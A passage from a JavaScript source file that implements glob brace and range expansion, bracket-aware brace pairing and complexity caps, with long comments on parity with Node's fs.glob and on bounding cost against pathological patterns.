  if (seg[j] === ']') j++
  j = seg.indexOf(']', j)
  // An empty body cannot actually occur (a `]` at `start` is consumed as a
  // member above), but the rule "no body, no class" is kept explicit.
  if (j === -1 || j === start) return -1
  return j + 1
}

/**
 * `closeOf[i]` — the index of the `}` matching a `{` at `i` in `seg`, or -1
 * when that `{` is unmatched (or `seg[i]` is not a `{`). One left-to-right
 * stack pass, so a matched pair is exactly the `{`/`}` a forward depth count
 * from `i` would stop at.
 *
 * #7951 — bracket-expression AWARE: a `{`/`}` inside a `[...]` class is a
 * class member, not brace syntax, so `{[}]a,b}`'s embedded `}` does not end
 * the group early. This is THIS MODULE'S rule, kept identical to
 * {@link expandBraces}'s pass-1 pairing so the per-segment and whole-pattern
 * paths never disagree on where a group ends. It is NOT a claim about
 * `fs.glob`: its brace expansion (`brace-expansion`'s `balanced-match`) knows
 * nothing about brackets at all. The two agree on `{a[}]b,fc}` (both yield
 * the alternatives `a[}]b` and `fc`) only because `brace-expansion` has a
 * separate rule that re-pairs a comma-less group's `}` as literal when a
 * `,…}` follows it — and they disagree on `{a,b[}]c}`, where `fs.glob` closes
 * the group at the bracketed `}`. The parity harness pins those shapes in
 * its #7951 known-difference bucket rather than claiming a parity that does
 * not hold.
 *
 * COST (#7951 review) — the previous per-`{` forward scan re-parsed every
 * bracket expression after that `{` on every call. A `{` that bracket-aware
 * pairing leaves unmatched (`{[}]`) scans to the end of the segment, and an
 * unclosed `[` costs a full `indexOf` to the end each time it is re-parsed.
 * Even held to 30 such `{` (under the host depth ceiling in `runGlob`),
 * `'{1..999}' + '{[}]'.repeat(30) + '['.repeat(1870)` cost ~2.2ms per
 * compile, times the 999 patterns `runGlob` compiles: 2.1s of CPU for one
 * Glob call, against ~90ms with this table (origin/main, pairing
 * bracket-oblivious, did not expand ranges at all). One pass per segment costs what
 * {@link parseSegmentTokens}'s own loop already costs (it too calls
 * {@link parseBracketExpr} at every `[`), whatever the number of `{`.
 */
function braceCloseTable(seg) {
  const n = seg.length
  const closeOf = new Int32Array(n).fill(-1)
  const stack = []
  // #7965 — only where a class ENDS matters here, so {@link bracketExprEnd}
  // (no source string, no object) rather than {@link parseBracketExpr}, and a
  // `[` past the last `]` is skipped without the scan that finds no `]` —
  // the same two moves {@link hostBraceNestingDepth} makes.
  const lastClose = seg.lastIndexOf(']')
  let j = 0
  while (j < n) {
    const c = seg[j]
    if (c === '[' && j < lastClose) {
      const end = bracketExprEnd(seg, j)
      if (end !== -1) { j = end; continue }
    }
    if (c === '{') stack.push(j)
    else if (c === '}' && stack.length > 0) closeOf[stack.pop()] = j
    j++
  }
  return closeOf
}

/**
 * The deepest `{` nesting {@link braceCloseTable}'s pairing reaches in `s` —
 * the same scan, keeping only the stack height. Every recursion
 * {@link parseSegmentTokens} and `advanceToken` perform is on a pair this
 * scan counts (and an unmatched `{` only raises it), so it is an upper bound
 * on their depth, which the bracket-oblivious `globPatternComplexityReason`
 * counter is not for this parser (see `runGlob`'s #7951 review note).
 *
 * COST — `runGlob` runs this over EVERY expanded pattern before the walk,
 * synchronously: up to 1,000 patterns of up to 2,000 chars, so it must be one
 * pass per pattern. It cannot instead run once over the raw pattern — an
 * expansion can nest far deeper than the pattern it came from (see the
 * runGlob note) — so its total is linear in the expansion's OUTPUT, the same
 * order as materializing that output and deduplicating it just before.
 *   - `lastClose`: an unclosed `[` costs {@link bracketExprEnd} a full
 *     `indexOf` to the end, so a run of them is quadratic per pattern —
 *     ~70ms for the 999 expansions of `{1..999}` + 1,990 `[`, against ~3ms
 *     when every `[` after the last `]` is skipped (it cannot open a class:
 *     no `]` follows it).
 *   - {@link bracketExprEnd}, not {@link parseBracketExpr}: the skip needs
 *     only where a class ends, and building each class's source cost ~6x on
 *     a run of closed classes (`[x]` x663 behind `{1..999}`: 34ms -> 6ms).
 * Measured, 999 expansions of each worst family: 3-6ms on the dev Mac; 6-16x
 * that under V8 block coverage (c8), which instruments this per-character
 * loop — which is why its tests compare against a control, not a clock.
 */
function hostBraceNestingDepth(s) {
  const lastClose = s.lastIndexOf(']')
  const n = s.length
  let depth = 0
  let max = 0
  let j = 0
  while (j < n) {
    const c = s.charCodeAt(j)
    if (c === 0x7b) { // {
      if (++depth > max) max = depth
    } else if (c === 0x7d) { // }
      if (depth > 0) depth--
    } else if (c === 0x5b && j < lastClose) { // [
      const end = bracketExprEnd(s, j)
      if (end !== -1) { j = end; continue }
    }
    j++
  }
  return max
}

/**
 * True when some `/`-segment of `pattern` — what `compileCaseCheck` hands to
 * {@link parseSegmentTokens} — nests braces deeper than
 * `GLOB_PATTERN_MAX_BRACE_DEPTH` as this host pairs them. ({@link expandBraces}
 * also recurses per nesting level, over the whole pattern, but it recurses
 * only on EXPANDING groups, one small frame each, and on origin/main it was
 * already bracket-aware; the parser and matcher are the deep frames.)
 */
function hostBraceDepthExceeded(pattern) {
  for (const seg of pattern.split('/')) {
    if (hostBraceNestingDepth(seg) > GLOB_PATTERN_MAX_BRACE_DEPTH) return true
  }
  return false
}

/**
 * Split a `{a,b,c}` body on top-level commas (commas inside nested `{}` don't
 * count). Two DIFFERENT bracket-awarenesses on purpose, matching
 * {@link braceCloseTable}/{@link expandBraces}'s own pass-1 exactly:
 *   - bracket-AWARE for nested-`{`/`}` DEPTH — a `{` or `}` inside a `[...]`
 *     class is a class member, never nested-brace syntax, so it must not
 *     perturb `depth` (an embedded `}`, e.g. the one inside `[}]`, would
 *     otherwise look like it closes a nested group that was never opened).
 *   - bracket-OBLIVIOUS for COMMAS — a comma inside a `[...]` class still
 *     splits, matching `fs.glob`'s own measured behavior exactly (`{a[,]b,c}`
 *     against real files named `a[`, `]b`, `c` matches all three; `{p[,q]r,s}`
 *     similarly splits 3 ways, not the 2 a bracket-aware split would give).
 * So a bracket span is scanned character-by-character for a comma (never
 * jumped over outright) while still being skipped for depth purposes.
 */
function splitTopLevelCommas(s) {
  const parts = []
  let depth = 0
  let start = 0
  let i = 0
  while (i < s.length) {
    if (s[i] === '[') {
      const parsed = parseBracketExpr(s, i)
      if (parsed) {
        for (let k = i; k < parsed.next; k++) {
          if (s[k] === ',' && depth === 0) {
            parts.push(s.slice(start, k))
            start = k + 1
          }
        }
        i = parsed.next
        continue
      }
    }
    if (s[i] === '{') depth++
    else if (s[i] === '}') depth--
    else if (s[i] === ',' && depth === 0) {
      parts.push(s.slice(start, i))
      start = i + 1
    }
    i++
  }
  parts.push(s.slice(start))
  return parts
}

/**
 * #7918 — cheap pre-check: does `pattern` contain a `/` character inside ANY
 * `{...}` group, at any nesting depth? When it does not, whole-pattern brace
 * expansion has nothing to offer over the existing per-segment `alt`-token
 * compiler — which is the common case (`*.{ts,js}`, `{a,b,c}/**`) and already
 * handles it in ONE walk with batched O(N) cost per option (see
 * `advanceToken`'s `alt` doc), a walk the general expand-then-union path below
 * cannot match: expanding an ordinary NON-spanning brace into separate
 * top-to-bottom tree walks would turn an ordinary chained-braces pattern into
 * a combinatorial fan-out of full walks, for a capability it never needed.
 * This gate keeps every such pattern on the fast, existing, already-tested
 * path — {@link expandBraces} only runs when this returns `true`.
 */
function hasSlashSpanningBrace(pattern) {
  let i = 0
  let braceDepth = 0
  while (i < pattern.length) {
    const c = pattern[i]
    if (c === '[') {
      const parsed = parseBracketExpr(pattern, i)
      if (parsed) { i = parsed.next; continue }
    }
    if (c === '{') braceDepth++
    else if (c === '}') { if (braceDepth > 0) braceDepth-- }
    else if (c === '/' && braceDepth > 0) return true
    i++
  }
  return false
}

/**
 * #7918 — BOUND on the whole-pattern brace expansion {@link hasSlashSpanningBrace}
 * gates: the pattern's own length and brace-nesting-depth caps
 * (`globPatternComplexityReason`, 2,000 chars / 32 levels) do not, by
 * themselves, bound the number of alternative STRINGS a chain of sibling
 * brace groups can expand to (`{a,b}{c,d}{e,f}...` — each additional group
 * multiplies the count, so a ~30-group chain well within the length cap
 * would already exceed a million). {@link expandBraces} computes the exact
 * expansion count FIRST, in one linear pass that saturates at
 * `GLOB_BRACE_EXPANSION_CAP + 1`, and refuses (returns `null`) before a single
 * alternative string is built when the count is over — never a partial
 * expansion, never a silent truncation.
 */
const GLOB_BRACE_EXPANSION_CAP = 1000

/**
 * #7951 — matches a `{X..Y}` / `{X..Y..S}` "sequence expression" group body
 * (the text strictly between `{` and its matching `}`) the same shape
 * `fs.glob` recognizes — verified directly: `{1..3}` → 1,2,3; `{01..03}` →
 * zero-padded; `{a..c}` → a,b,c; `{3..1}`/`{c..a}` → descending; `{1..10..2}`
 * → stepped. `$`-anchored on both alternatives: a stray extra character,
 * including a comma, fails both and falls through to ordinary comma-group /
 * literal handling — a range and a comma-alternation are mutually exclusive
 * by construction, never a precedence question.
 *
 * Two shapes only: an optionally-signed decimal integer on both sides
 * (optionally-signed decimal step), or a single ASCII letter on both sides
 * (same optional step). A NON-letter, non-digit single-character endpoint
 * (`{^..a}`) is deliberately NOT recognized as a range here — a narrower
 * scope than a hypothetical arbitrary-code-point walk, chosen because no
 * real Glob call needs a punctuation-to-punctuation range. `fs.glob`'s own
 * `brace-expansion` uses these same two regexes (read from Node 22's bundled
 * copy), so `{[..]}` is not a range there either: both leave it literal and
 * hand `[..]` to the class parser.
 */
const GLOB_BRACE_RANGE_RE = /^(-?\d+)\.\.(-?\d+)(?:\.\.(-?\d+))?$|^([A-Za-z])\.\.([A-Za-z])(?:\.\.(-?\d+))?$/

/**
 * Parse a range GROUP BODY against {@link GLOB_BRACE_RANGE_RE}. Returns
 * `null` when the body does not match, OR when it matches but the step is
 * zero (`{1..10..0}`) — which `fs.glob` itself does not fail gracefully for
 * (measured directly: it THROWS `RangeError: Invalid array length`,
 * synchronously, from inside its own iterator, not a "no matches" result).
 * Refusing to treat a zero step as a range at all — falling back to ordinary
 * literal `{...}` handling, the same as any other non-range body — is a
 * deliberate divergence: this module never throws synchronously out of
 * pattern compilation for attacker-controlled input. The permanent parity
 * harness (byok-glob-fs-glob-parity.test.js) deliberately excludes a
 * zero-step pattern from its oracle-based table for the same reason ITS
 * oracle call would crash outright — see that file's comment on the `range/`
 * pattern block; byok-tool-executor.test.js's "range expansion (#7951)"
 * describe block pins the fail-closed behavior directly instead.
 *
 * Returns `{ count, nth(k) }` on success. `count` is computed ARITHMETICALLY
 * — no iteration, so it stays cheap for a range far too large to ever
 * materialize (`{1..999999999999}`) — and `nth(k)` (0-indexed) lazily
 * formats the k-th member. `nth` is only ever called by {@link expandBraces}'s
 * `build` pass, itself only reached once the WHOLE pattern's total expansion
 * count has already been proven `<= GLOB_BRACE_EXPANSION_CAP` — the same
 * count-before-materialize discipline #7945 established for comma groups.
 * A count of exactly 1 (`{5..5}`, `{1..3..5}`) is still an expansion: the
 * braces and the `..` are replaced by the one member.
 *
 * EXACT INTEGERS (#7951 review) — a numeric range is computed in BigInt, not
 * Number. `\d+` has no length limit, and in float arithmetic two equal
 * 400-digit endpoints are both `Infinity`, so `end - start` is `NaN` and the
 * count was `NaN`: every `>= cap` comparison false, and the group silently
 * expanded to NOTHING (a "No matches" for a pattern that names a real file).
 * Past 2^53 a float also rounds (`9007199254740993` → `...992`) and prints
 * in exponent form (`1e+21`). BigInt keeps every endpoint, step, count and
 * member exact at any length, for ~0.04ms at 2,000 digits. `fs.glob` itself
 * uses float arithmetic and THROWS `RangeError: Invalid array length` on
 * these shapes (its loop stops advancing once `i + step === i`), so there is
 * no oracle answer to match; the exact expansion is the one bash gives.
 *
 * PADDING (verified directly against `fs.glob`, and read from its bundled
 * `brace-expansion`: `pad = n.some(isPadded)` over ALL THREE parts, width
 * from the two endpoints only): when any of start, end or step has a leading
 * zero after its optional sign (`/^-?0\d/` — a lone `"0"` does not count, it
 * has no second digit to pad), every generated member is zero-padded so its
 * own printed length (sign included) equals the WIDER of the two endpoints'
 * own printed lengths: `{001..10}` and `{1..010}` both produce
 * `001, 002, ... 010` (width 3, from whichever side is wider),
 * `{1..10..01}` produces `01, 02, ... 10` (the padded STEP turns padding on;
 * width 2 comes from `10`), and `{-01..1}` produces `-01, 000, 001` (width 3
 * — the `-` counts toward the width, so a positive member gets one more zero
 * than the padded positive endpoint's own digit count).
 *
 * LETTER RANGES: both endpoints must independently be a single ASCII letter
 * — mixed case is legal (verified: `{a..C}` and `{Z..a}` both expand). The
 * walk is a raw UTF-16 code-unit step between the two endpoints inclusive,
 * matching `fs.glob`'s own observed behavior even when it steps through
 * non-letter code points in between a mixed-case pair (`{Z..a}` yields
 * `Z [ ] ^ _ ` a` plus one EMPTY member): the backslash code point becomes
 * an empty string, exactly as `brace-expansion` does (`if (c === '\\') c = ''`
 * — verified: `x{Z..a}y` matches a real `xy` and never a real `x\y`). A range
 * member can therefore be empty, so `.{Z..a}.` produces a `..` text segment;
 * that is harmless here because {@link walkGlob} only ever descends into
 * entries `opendir` returns, and `opendir` never returns `.` or `..`.
 */
function parseRangeGroup(body) {
  const m = GLOB_BRACE_RANGE_RE.exec(body)
  if (!m) return null
  if (m[1] !== undefined) {
    const startRaw = m[1]
    const endRaw = m[2]
    const stepRaw = m[3]
    const start = BigInt(startRaw)
    const end = BigInt(endRaw)
    const signedStep = stepRaw === undefined ? 1n : BigInt(stepRaw)
    const step = signedStep < 0n ? -signedStep : signedStep
    if (step === 0n) return null // refuse, never divide by zero — see the doc above
    const padded = [startRaw, endRaw, stepRaw].some((s) => s !== undefined && /^-?0\d/.test(s))
    const width = padded ? Math.max(startRaw.length, endRaw.length) : 0
    const dir = end >= start ? 1n : -1n
    const span = end >= start ? end - start : start - end
    // Exact as a BigInt; as a Number it is exact up to 2^53 and only ever
    // compared against the cap beyond that (never NaN — at worst Infinity).
    const count = Number(span / step + 1n)
    return {
      count,
      nth(k) {
        const val = start + dir * step * BigInt(k)
        const sign = val < 0n ? '-' : ''
        const digits = (val < 0n ? -val : val).toString()
        return sign + (padded ? digits.padStart(Math.max(0, width - sign.length), '0') : digits)
      },
    }
  }
  const startCh = m[4]
  const endCh = m[5]
  const stepRaw = m[6]
  const rawStep = stepRaw === undefined ? 1 : Math.abs(Number(stepRaw))
  if (!(rawStep > 0)) return null
  // Two letters are at most 57 code units apart ('A'..'z'), so any step past
  // that yields the start alone. Clamping keeps `step * k` finite: a 400-digit
  // step is `Infinity` as a Number, and `Infinity * 0` is NaN, which made
  // `nth(0)` a NUL character instead of the start letter (#7951 review).
  const step = Math.min(rawStep, 64)
  const startCode = startCh.charCodeAt(0)
  const endCode = endCh.charCodeAt(0)
  const dir = endCode >= startCode ? 1 : -1
  const count = Math.floor(Math.abs(endCode - startCode) / step) + 1
  return {
    count,
    nth(k) {
      const ch = String.fromCharCode(startCode + dir * step * k)
      return ch === '\\' ? '' : ch
    },
  }
}

/**
 * #7951 — cheap pre-check, the same shape as {@link hasSlashSpanningBrace}:
 * does `pattern` contain a brace GROUP (bracket-expression-aware, matching
 * {@link expandBraces}'s own group-boundary scan) whose body is shaped like a
 * `{X..Y}` / `{X..Y..S}` range? A range has no representation in the
 * per-segment `alt`-token compiler (`parseSegmentTokens` never expands
 * `..`), so — like a slash-spanning brace — it needs the whole-pattern
 * expand-then-union path {@link expandBraces} provides. This tests only the
 * SHAPE via {@link GLOB_BRACE_RANGE_RE}; a shape {@link parseRangeGroup}
 * later refuses for its own reasons (a zero step) is still routed to
 * `expandBraces` and simply falls back to literal `{...}` text there — a
 * wasted gate trigger, never a correctness gap.
 *
 * The bracket skip below (#7951 review) makes the gate's notion of a group
 * EXACTLY `expandBraces`'s: `x[{1..3}]` is a bracket expression, not a range,
 * to both. Without the skip the gate would be a strict superset (it would
 * fire on `x[{1..3}]`, and `expandBraces` would hand the pattern back
 * unchanged), so the skip changes cost, not results — which is why it is
 * pinned by a direct call to this function and cannot be pinned through Glob.
 */
function hasRangeBrace(pattern) {
  let i = 0
  const starts = []
  while (i < pattern.length) {
    const c = pattern[i]
    if (c === '[') {
      const parsed = parseBracketExpr(pattern, i)
      if (parsed) { i = parsed.next; continue }
    }
    if (c === '{') {
      starts.push(i + 1)
    } else if (c === '}') {
      if (starts.length > 0) {
        const start = starts.pop()
        if (GLOB_BRACE_RANGE_RE.test(pattern.slice(start, i))) return true
      }
    }
    i++
  }
  return false
}

/**
 * #7918 — expand every brace GROUP in the raw `pattern`, globally (before any
 * `/`-split), into its alternative combinations. `compileCaseCheck` splits on
 * `/` before parsing braces at all, so `{a,b/c}` (a brace alternative whose
 * OPTIONS themselves contain `/`) has no representation in the compiled
 * per-segment matcher — a real capability loss versus pre-#7910 `main`, which
 * called `fs.glob` directly and got its native, slash-spanning brace expansion
 * for free. Each returned string is compiled and walked independently by
 * {@link runGlob}, results unioned.
 *
 * WHAT IS A GROUP: a `{` paired with its `}` by one left-to-right scan that
 * skips bracket expressions exactly as {@link parseBracketExpr} delimits them
 * for the PAIRING itself (a `{` or `}` inside `[...]` is a class member, not
 * brace syntax — the same rule as the per-segment {@link braceCloseTable}, so
 * the two paths agree on where a group ends; `fs.glob`'s brace expansion is
 * bracket-oblivious and agrees only on some shapes — see that function's doc
 * and the parity harness's #7951 known-difference bucket). Its alternatives
 * are either:
 *   - the top-level-comma-separated pieces of the body, each expanded
 *     recursively — #7951: comma-splitting is deliberately bracket-OBLIVIOUS
 *     (the opposite awareness from pairing), matching `fs.glob`'s own
 *     measured behavior exactly (`{a[,]b,c}` against real files named `a[`,
 *     `]b`, `c` matches all three — a bracket-aware split would only ever
 *     see 2 alternatives, not 3); or
 *   - the members of a `{X..Y}` / `{X..Y..S}` range (#7951, when the body has
 *     no top-level comma and matches {@link GLOB_BRACE_RANGE_RE} — see
 *     {@link parseRangeGroup}).
 * Sibling groups multiply. An unmatched `{` is a literal. A matched `{...}`
 * with neither a top-level comma nor a valid range body (`{x}`,
 * `{nested/dup}`) is NOT expanded here — its braces stay in the output
 * verbatim (anything expandable nested inside it still expands) — which is
 * `fs.glob`'s own rule (its brace expansion leaves `{nested/dup}` alone, so
 * it names a literal `{nested`/`dup}` path) and exactly what pre-#7918 code
 * did with such a pattern: the per-segment compiler still sees the same text
 * it always saw (see that compiler's own #7951 fix for the same rule).
 *
 * COST (review of #7918, extended by #7951's range support) — this runs
 * synchronously on the daemon's event loop, where the walk's deadline race
 * cannot interrupt it, so it must be bounded by the pattern's LENGTH, not by
 * what the pattern expands to. The first implementation re-scanned every
 * candidate string from its start once per brace group, calling
 * `parseBracketExpr` (an O(n) scan to the next `]`) at every `[` it passed:
 * O(groups × strings × n²). Measured on a 1,998-char pattern well inside
 * every existing cap (a run of unclosed `[`, eight two-way groups plus one
 * slash-spanning one, then ~330 one-option `{q}` groups), that was 292
 * SECONDS of blocked event loop — every session, every WebSocket client, the
 * tunnel health checks, frozen. Now: one O(n) pass pairs braces and records
 * each group's top-level commas (a bracket expression's end is an O(1)
 * lookup in a precomputed next-`]` table instead of a scan), one O(n) pass
 * computes the exact count — for a range group this is one O(1) arithmetic
 * division, NEVER a loop over the range's own members, so `{1..100000}` and
 * `{a..z}{a..z}{a..z}` cost the same handful of operations as `{1..2}` — and
 * that pass saturates at `GLOB_BRACE_EXPANSION_CAP + 1` no matter how the
 * cap is approached (comma multiplication or range arithmetic), and only an
 * under-cap pattern is materialized, at O(count × n) — at most 1,000 strings
 * of at most 2,000 characters.
 *
 * @param {string} pattern
 * @returns {string[]|null} The expanded patterns (`[pattern]` when nothing
 *   expands), or `null` when there would be more than
 *   {@link GLOB_BRACE_EXPANSION_CAP}.
 */
function expandBraces(pattern) {
  const n = pattern.length
  // nextClose[j] — index of the first ']' at or after j, or -1.
  const nextClose = new Int32Array(n + 1)
  nextClose[n] = -1
  for (let j = n - 1; j >= 0; j--) nextClose[j] = pattern[j] === ']' ? j : nextClose[j + 1]
  // Exactly `parseBracketExpr(pattern, i)?.next ?? -1`, in O(1): same
  // optional `!`/`^`, same leading-`]`-is-a-member rule, same "no closing
  // `]`" and "empty body" nulls.
  const bracketEnd = (i) => {
    let j = i + 1
    if (pattern[j] === '!' || pattern[j] === '^') j++
    const start = j
    if (pattern[j] === ']') j++
    if (j >= n) return -1
    const close = nextClose[j]
    return close === -1 || close === start ? -1 : close + 1
  }

  // Pass 1 — pair every '{' with its '}' (BRACKET-AWARE: a `[...]` span is
  // skipped so any `{`/`}` inside it never affects pairing/depth — #7951)
  // and record each group's top-level commas (BRACKET-OBLIVIOUS: a comma
  // inside a `[...]` span still counts, matching `fs.glob` — #7951, see
  // `expandBraces`'s own doc above). The two awarenesses are opposite on
  // purpose, so a `[...]` span is scanned character-by-character for a `,`
  // instead of being jumped over outright, even though it IS still jumped
  // over for the purpose of `{`/`}` structural matching.
  const closeOf = new Int32Array(n).fill(-1)
  const commasOf = new Map()
  const stack = []
  for (let i = 0; i < n;) {
    const c = pattern[i]
    if (c === '[') {
      const end = bracketEnd(i)
      if (end !== -1) {
        if (stack.length > 0) {
          const top = stack[stack.length - 1]
          for (let k = i; k < end; k++) {
            if (pattern[k] === ',') commasOf.get(top).push(k)
          }
        }
        i = end
        continue
      }
    }
    if (c === '{') {
      stack.push(i)
      commasOf.set(i, [])
    } else if (c === '}') {
      if (stack.length > 0) closeOf[stack.pop()] = i
    } else if (c === ',' && stack.length > 0) {
      commasOf.get(stack[stack.length - 1]).push(i)
    }
    i++
  }
  // #7951 — a group with no top-level comma may still be a RANGE
  // (`parseRangeGroup`, cached per group index since both `count` and
  // `build` need it). `groupKind` is the single source of truth for whether
  // a group expands at all, and how.
  const rangeOf = new Map()
  function groupKind(i) {
    if (commasOf.get(i).length > 0) return 'comma'
    if (!rangeOf.has(i)) rangeOf.set(i, parseRangeGroup(pattern.slice(i + 1, closeOf[i])))
    return rangeOf.get(i) ? 'range' : null
  }
  const expands = (i) => pattern[i] === '{' && closeOf[i] !== -1 && groupKind(i) !== null
  function alternatives(i) {
    const ranges = []
    let start = i + 1
    for (const comma of commasOf.get(i)) { ranges.push([start, comma]); start = comma + 1 }
    ranges.push([start, closeOf[i]])
    return ranges
  }

  // Pass 2 — the exact count, saturating at CAP + 1. Every position is
  // visited by exactly one call (an expanding group hands each of its
  // alternatives to one recursive call and is then jumped over), so this is
  // O(n) no matter what the pattern expands to — a range group's own count
  // is one O(1) arithmetic division (`rangeOf.get(i).count`), never a loop
  // over its members.
  const OVER = GLOB_BRACE_EXPANSION_CAP + 1
  function count(lo, hi) {
    let total = 1
    for (let i = lo; i < hi;) {
      if (pattern[i] === '[') {
        const end = bracketEnd(i)
        if (end !== -1) { i = end; continue }
      }
      if (expands(i)) {
        let sum
        if (groupKind(i) === 'range') {
          sum = rangeOf.get(i).count
          if (sum >= OVER) return OVER
        } else {
          sum = 0
          for (const [s, e] of alternatives(i)) {
            sum += count(s, e)
            if (sum >= OVER) return OVER
          }
        }
        total *= sum
        if (total >= OVER) return OVER
        i = closeOf[i] + 1
        continue
      }
      i++
    }
    return total
  }
  const total = count(0, n)
  if (total >= OVER) return null
  // No `total === 1` short-circuit (#7951 review): a total of 1 no longer
  // means "nothing expands" — a one-member range (`{5..5}`, `{1..3..5}`)
  // still replaces its braces with that member. `build` returns exactly
  // `[pattern]` when no group expands, in the same O(n).

  // Pass 3 — materialize (only reached with total <= CAP). A range group's
  // members are formatted lazily here, one `nth(k)` call per member — never
  // before this point, and never for a group whose count alone already
  // proved the whole pattern over cap.
  function build(lo, hi) {
    let outs = ['']
    let literalFrom = lo
    for (let i = lo; i < hi;) {
      if (pattern[i] === '[') {
        const end = bracketEnd(i)
        if (end !== -1) { i = end; continue }
      }
      if (expands(i)) {
        const literal = pattern.slice(literalFrom, i)
        let alts
        if (groupKind(i) === 'range') {
          const info = rangeOf.get(i)
          alts = []
          for (let k = 0; k < info.count; k++) alts.push(info.nth(k))
        } else {
          alts = []
          for (const [s, e] of alternatives(i)) for (const a of build(s, e)) alts.push(a)
        }
        const next = []
        for (const o of outs) for (const a of alts) next.push(o + literal + a)
        outs = next
        i = closeOf[i] + 1
        literalFrom = i
        continue
      }
      i++
    }
    const tail = pattern.slice(literalFrom, hi)
    return tail ? outs.map((o) => o + tail) : outs
  }
  return build(0, n)
}

/**
 * Sentinel distinguishing a `**` (globstar) pattern segment from a compiled
 * per-segment RegExp in {@link compileCaseCheck}'s `matchers` array. A Symbol
 * rather than the string `'**'` so it can never collide with a RegExp value.
 */
const CASE_CHECK_GLOBSTAR = Symbol('globstar')

/**
 * #7910 review — true when a {@link parseSegmentTokens} token array contains
 * no `star` (`*`) or `any` (`?`) token anywhere, including recursively inside
 * every alternative of an `alt` (`{a,b}`) token. `lit`, `class` (a bracket
 * expression — `[s]`, `[a-z]`) and `none` (an unparseable class, matches
 * nothing) all count as determinate on their own. Verified directly against
 * Node 22's `glob()` as the exact line it draws for two behaviors `walkGlob`
 * has to replicate (see its two call sites): following a symlinked directory,
 * and letting a trailing `**` close with zero width onto something that
 * isn't a directory. Both apply for a literal, bracket-class, or brace
 * segment naming the entry; neither applies when a bare `*`/`?` is what
 * matched it — a bracket class is syntactically a "wildcard" too, but Node's
 * own matcher treats it as determinate enough to follow/close on, same as a
 * literal.
 */
function isDeterminateSegmentTokens(tokens) {
  return tokens.every((t) => {
    if (t.t === 'star' || t.t === 'any') return false
    if (t.t === 'alt') return t.options.every(isDeterminateSegmentTokens)
    return true // 'lit', 'class', 'none'
  })
}

/**
 * COMPLEXITY BOUND (#7898 round 4) — the worst-case cost of the whole
 * segment matcher (`compileCaseCheck` + the per-name matching it drives,
 * everything below this comment), stated once here rather than re-derived
 * per round. Every prior round of this PR's review (1 through 3) found a NEW
 * super-linear blow-up in this code; this is the bound that is supposed to
 * end that pattern, by covering every construct the matcher accepts, not
 * just the one a given round happened to fuzz.
 *
 * #7901 — this bound covers BOTH callers of the matcher: `caseCheckPasses`
 * (a full path's real segments, known up front — still exercised directly by
 * this file's own test suite) and `walkGlob`'s own per-directory-entry use of
 * `segmentMatches`, which is the SAME per-segment token-array DP, just
 * invoked incrementally as the walk discovers each real name instead of
 * post-hoc over an already-known path. The cost accounting below is
 * unchanged either way — it was always per-segment-matched, not tied to
 * which function happens to call it.
 *
 * Notation:
 *   P = `pattern.length` (the whole Glob pattern, all `/`-segments combined).
 *   N = length of one real on-disk path SEGMENT name (a single filename or
 *       directory name, not the whole path).
 *   D = number of path segments in one candidate match (path depth).
 *   M = number of real directory entries the matcher is invoked on for one
 *       Glob call — bounded above by `globMaxEntriesVisited()` (2,000,000 default)
 *       in `walkGlob`, or by `GLOB_COLLECT_CEILING` (50,000) for the matches
 *       `caseCheckPasses` is called on directly.
 *
 * Split into a one-time PARSE and a per-match MATCH phase:
 *
 * PARSE — `compileCaseCheck`, called exactly once per Glob call, by `runGlob`
 * before the walk starts, splits on `/` and parses each segment via
 * `parseSegmentTokens`. For every construct
 * except nested braces, parsing a segment is O(segment length) — brackets,
 * chained (non-nested) `{...}` groups, and runs of `*`/`?` all consume their
 * own text once, so summed across all segments this is O(P). Chain-nested
 * braces (`{a,{b,{c,d}}}`, extended to depth d) are the exception:
 * brace pairing (then a per-`{` scan, since #7951 review one
 * {@link braceCloseTable} pass per parsed string) + `splitTopLevelCommas`
 * re-scan the shrinking remainder
 * at EVERY nesting level, so parse cost for one chain is O(d × average
 * remaining length) = O(d²) when d is left unbounded (measured: 0.16ms at
 * d=10, 301.88ms at d=4000/30,890 chars — quadratic scaling confirmed). Since
 * d ≤ P/2 for any nesting shape, this is O(P²) unbounded, which is why
 * `globPatternComplexityReason` (tool-transforms.js) now caps BOTH P (2,000
 * chars) and nesting depth (32 levels) before any of this runs — bounding
 * either alone would work; both are cheap and the depth cap also closes the
 * separate stack-overflow hazard below. Under that cap, PARSE is O(P)
 * (32 is a constant multiplier).
 *
 * MATCH — the per-segment `segmentMatches` DP, invoked once per real
 * directory entry (≤ M times), whether via `caseCheckPasses`'s own path-level
 * DP that aligns pattern segments (including any number of `**`, at any
 * position) against a match's D real segments — O(S × D), where S is the
 * pattern's segment count (S ≤ P) — or via `walkGlob`'s equivalent
 * incremental frontier update, one real segment at a time, which does the
 * same S-segments-of-work per entry without ever materializing a full D-long
 * real-segments array. Within one aligned non-`**` segment,
 * `segmentMatches` walks that segment's token tree: `*`/`?`/bracket-class
 * tokens are O(N) each; a `{a,b}` token is O(N) PER OPTION, batched over the
 * whole reachable-offset set rather than per-offset (the round-3 fix,
 * `65831e075`) — without that batching, an `alt` token costs O(N ×
 * |reachable|) = O(N²) worst case, which is exactly what `65831e075` closed
 * (12.96s for 20×`{*a,*b}` against a 5000-char name, down to 9.41ms after).
 * Because `advanceToken` commutes with set union for every token type (see
 * its own doc), this batched cost is paid ONCE per token regardless of brace
 * nesting shape, and total token count across a whole segment (leaves plus
 * `alt` nodes, nested or chained) is bounded by that segment's own length —
 * so one `segmentMatches` call is O(segment length × N), and summed across a
 * pattern's segments, one `caseCheckPasses` call is O(P × N). Brace
 * alternatives inside a `**`-adjacent segment, or a segment sitting between
 * two `**`s, are ordinary segments to this accounting — `**` itself costs no
 * per-character work at all (`CASE_CHECK_GLOBSTAR` accepts any already-real
 * segment unconditionally). Across all M candidates: O(M × P × N). #7901 —
 * `walkGlob`'s own I/O is cheaper than this bound needs: each real directory
 * is `opendir`'d exactly ONCE regardless of how many entries it contains
 * (unlike the pre-#7901 `realSegmentNames`, deleted by this fix, which
 * `readdir`'d per PATH SEGMENT of every candidate — cached, but still
 * O(M × D) amortized); the walk's directory-open cost is O(number of real
 * directories under `realRoot` that are actually visited), which this
 * accounting does not need to charge against the matcher's own bound at all.
 *
 * TOTAL, under the complexity cap: O(P) one-time parse + O(M × P × N) match —
 * polynomial in every one of P, N, D, M, with no term left unbounded by an
 * attacker-controlled input.
 *
 * WHAT THE TIME BOUND DOES NOT COVER: `parseSegmentTokens` (parse) and
 * `advanceToken`/`advanceTokens` (match, the `alt` branch) are RECURSIVE, one
